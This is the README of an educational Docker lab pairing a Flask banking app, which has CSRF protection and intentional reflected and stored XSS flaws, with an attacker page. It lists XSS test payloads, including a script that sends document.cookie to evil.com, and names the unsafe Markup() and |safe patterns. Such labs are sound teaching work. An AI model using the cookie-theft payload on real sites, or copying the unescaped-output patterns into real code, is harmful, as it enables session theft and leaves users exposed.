# Security Concepts Demonstration

This Docker Compose setup demonstrates **Cross-Site Request Forgery (CSRF)** protection and **Cross-Site Scripting (XSS)** vulnerabilities for educational and security testing purposes.

## 🎯 Security Concepts Covered

### CSRF (Cross-Site Request Forgery)

Cross-Site Request Forgery (CSRF) is an attack that forces an end user to execute unwanted actions on a web application in which they're currently authenticated. CSRF attacks exploit the trust that a web application has in the user's browser.

**This application demonstrates:**
- ✅ **CSRF Protection:** All state-changing POST requests require CSRF token validation
- ✅ **SameSite Cookie Protection:** Session cookies use `SameSite=Lax` for additional CSRF protection
- ✅ **HttpOnly Cookies:** Session cookies are marked as `HttpOnly` to prevent XSS attacks from reading them

### XSS (Cross-Site Scripting)

Cross-Site Scripting (XSS) is an attack where malicious scripts are injected into trusted websites. When users view the page, the malicious script executes in their browser.

**This application demonstrates:**
- ⚠️ **Reflected XSS:** Search feature reflects user input without sanitization (using `Markup()`)
- ⚠️ **Stored XSS:** Transaction notes are stored and displayed without sanitization (using `|safe` filter)

## 📁 Project Structure

```
security_concepts/
├── docker-compose.yml          # Orchestrates both services
├── vulnerable-app/             # The vulnerable banking application
│   ├── Dockerfile
│   ├── requirements.txt
│   └── app.py                 # Flask app with CSRF protection & XSS vulnerabilities
└── malicious-site/             # The attacker's malicious website
    ├── Dockerfile
    ├── nginx.conf
    └── index.html             # Malicious page that performs CSRF
```

## 🚀 Quick Start

### Prerequisites

- Docker and Docker Compose installed
- A web browser

### Running the Simulation

1. **Start the services:**
   ```bash
   docker-compose up --build
   ```

2. **Access the applications:**
   - **Vulnerable Banking App:** http://localhost:8080
   - **Malicious Attacker Site:** http://localhost:8081

3. **Test the security features:**

   **CSRF Protection Testing:**
   - Open http://localhost:8080 in your browser
   - Login with credentials:
     - Username: `alice`, Password: `password123`
     - Or Username: `bob`, Password: `password123`
   - Try to perform actions (change email, transfer money) - these are now protected with CSRF tokens
   - Open a new tab and navigate to http://localhost:8081
   - Click the "Claim Your Prize Now!" button
   - Notice: The CSRF attack should now be **blocked** because the malicious site doesn't have the CSRF token!

   **XSS Vulnerability Testing:**
   - While logged into the banking app (http://localhost:8080):
     - **Reflected XSS:** Try searching for: `<script>alert('XSS!')</script>`
     - **Stored XSS:** Add a transaction note containing: `<script>alert('Stored XSS!')</script>`
     - Refresh the page to see the stored XSS payload execute again

## 🔍 How the Attacks Work

### CSRF Attack (Now Blocked)

1. **User Authentication:** The user logs into the banking app (localhost:8080), which sets a session cookie in their browser.

2. **Malicious Site Visit:** The user visits the malicious site (localhost:8081) while still authenticated to the banking app.

3. **Automatic Request:** The malicious page contains hidden forms that automatically submit POST requests to the banking app's endpoints (`/change-email` and `/transfer`).

4. **Browser Behavior:** The browser automatically includes the session cookie (from localhost:8080) with these cross-site requests, because the user is still authenticated.

5. **CSRF Protection:** The app now **rejects** the request because:
   - The request lacks a valid CSRF token
   - The server validates the CSRF token from the session
   - The malicious site cannot access the CSRF token (SameSite cookie protection)

6. **Attack Blocked:** The user receives a 403 Forbidden error, preventing unauthorized actions.

### XSS Attacks (Currently Vulnerable)

**Reflected XSS (Search Feature):**
1. User enters malicious script in the search box: `<script>alert('XSS!')</script>`
2. The search query is reflected in the response using `Markup()` which disables HTML escaping
3. The browser executes the malicious script when the page loads
4. The script can steal cookies, redirect users, or perform other malicious actions

**Stored XSS (Transaction Notes):**
1. User adds a note containing malicious script: `<script>alert('Stored XSS!')</script>`
2. The note is stored as `Markup()` object without sanitization
3. Every time the notes are displayed, the script executes using the `|safe` filter
4. All users viewing the notes will have the script execute in their browsers

## 🛡️ Security Status

### ✅ CSRF Protection (Implemented)

The app now includes CSRF protection:

- ✅ **CSRF Token Validation:** All state-changing POST requests validate CSRF tokens
- ✅ **SameSite Cookie Attributes:** Session cookies use `SameSite=Lax` for additional protection
- ✅ **HttpOnly Cookies:** Session cookies are `HttpOnly` to prevent XSS cookie theft
- ✅ **Double-Submit Cookie Pattern:** CSRF tokens stored in session and included in forms
- ✅ **403 Error Handler:** Invalid CSRF tokens result in a clear error message

### ⚠️ XSS Vulnerabilities (Currently Present)

The app demonstrates XSS vulnerabilities:

- ⚠️ **Reflected XSS:** Search feature uses `Markup()` to disable HTML escaping
  - Location: `/search` endpoint
  - Attack vector: URL parameter reflected directly in HTML response
  
- ⚠️ **Stored XSS:** Transaction notes stored as `Markup()` and displayed with `|safe` filter
  - Location: `/add-note` endpoint and dashboard notes display
  - Attack vector: Persistent malicious scripts stored in user data

## 🔒 Security Best Practices

### CSRF Prevention (✅ Implemented in this app)

1. **CSRF Tokens:** ✅ Unique, unpredictable token in each form, validated on the server
2. **SameSite Cookies:** ✅ `SameSite=Lax` set on session cookies
3. **Double Submit Cookies:** ✅ Token stored in both session cookie and form field, verified match
4. **HttpOnly Cookies:** ✅ Prevents XSS attacks from stealing CSRF tokens via JavaScript

**Additional CSRF Prevention (Not implemented, but recommended):**
- Origin/Referer Validation: Verify the `Origin` or `Referer` header matches expected domain
- Custom Headers: Require custom headers (not automatically sent by browsers)

### XSS Prevention (⚠️ Not yet implemented - vulnerabilities demonstrated)

1. **Input Sanitization:** Use proper escaping instead of `Markup()` and `|safe` filters
   - Flask's `render_template_string` automatically escapes by default - don't disable it!
   - Use libraries like `bleach` for HTML sanitization if HTML is required

2. **Output Encoding:** Always encode user input when displaying:
   - Use `{{ variable }}` (auto-escaped) instead of `{{ variable|safe }}`
   - Never use `Markup()` on untrusted user input

3. **Content Security Policy (CSP):** Set HTTP headers to restrict script execution:
   - `Content-Security-Policy: default-src 'self'`
   - Prevents inline scripts and external script sources

4. **Input Validation:** Validate and whitelist allowed input formats
   - Reject or sanitize HTML/JavaScript in user input
   - Use strict input validation rules

5. **HttpOnly Cookies:** ✅ Already implemented - prevents XSS from stealing session cookies

## 📝 Testing Scenarios

### CSRF Protection Testing

**Scenario 1: CSRF Attack Blocked**
- Log into the banking app
- Visit the malicious site (http://localhost:8081) and click the "Claim Your Prize Now!" button
- **Expected Result:** Attack is blocked with 403 Forbidden error
- **Why:** The malicious site cannot access the CSRF token required for POST requests

**Scenario 2: Valid CSRF Request**
- Log into the banking app
- Use the forms directly on the banking app dashboard
- **Expected Result:** Actions succeed because valid CSRF tokens are included
- **Why:** The app generates and validates CSRF tokens for legitimate requests

**Scenario 3: CSRF Protection Verification**
- Try to submit a form without a CSRF token (using browser dev tools)
- **Expected Result:** 403 Forbidden error
- **Why:** Server validates CSRF token before processing requests

### XSS Vulnerability Testing

**Scenario 4: Reflected XSS Attack**
- Log into the banking app
- In the search box, enter: `<script>alert('Reflected XSS!')</script>`
- Click "Search"
- **Expected Result:** Alert popup appears with "Reflected XSS!"
- **Why:** Search query is reflected using `Markup()` which disables HTML escaping

**Scenario 5: Stored XSS Attack**
- Log into the banking app
- Add a transaction note containing: `<script>alert('Stored XSS!')</script>`
- Click "Add Note"
- **Expected Result:** Alert popup appears immediately
- Refresh the page
- **Expected Result:** Alert popup appears again (script stored and re-executed)
- **Why:** Notes are stored as `Markup()` objects and displayed with `|safe` filter

**Scenario 6: XSS Cookie Theft (Conceptual)**
- Try entering: `<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>`
- **Expected Result:** Browser attempts to redirect to evil.com with cookies (in real attack)
- **Note:** This is blocked in this demo because cookies are HttpOnly, but demonstrates the concept

## 🛑 Stopping the Services

```bash
docker-compose down
```

To remove all data:
```bash
docker-compose down -v
```

## ⚠️ Security Warning

**This is for educational purposes only!** Do not use these techniques on systems you don't own or have explicit permission to test. Always implement proper CSRF protection and XSS prevention in production applications.

**Note:** This application intentionally demonstrates:
- ✅ CSRF protection mechanisms (to learn how to properly implement them)
- ⚠️ XSS vulnerabilities (to understand the risks and learn prevention)

## 📚 Additional Resources

### CSRF Protection
- [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [MDN Web Docs: CSRF](https://developer.mozilla.org/en-US/docs/Glossary/CSRF)
- [Flask-WTF CSRF Protection](https://flask-wtf.readthedocs.io/en/stable/csrf.html)
- [SameSite Cookie Attribute](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie/SameSite)

### XSS Prevention
- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [MDN Web Docs: XSS](https://developer.mozilla.org/en-US/docs/Glossary/Cross-site_scripting)
- [Content Security Policy (CSP)](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [Flask Security: Template Auto-escaping](https://flask.palletsprojects.com/en/stable/templating/#auto-escaping)

### General Security
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [Flask Security Best Practices](https://flask.palletsprojects.com/en/stable/security/)
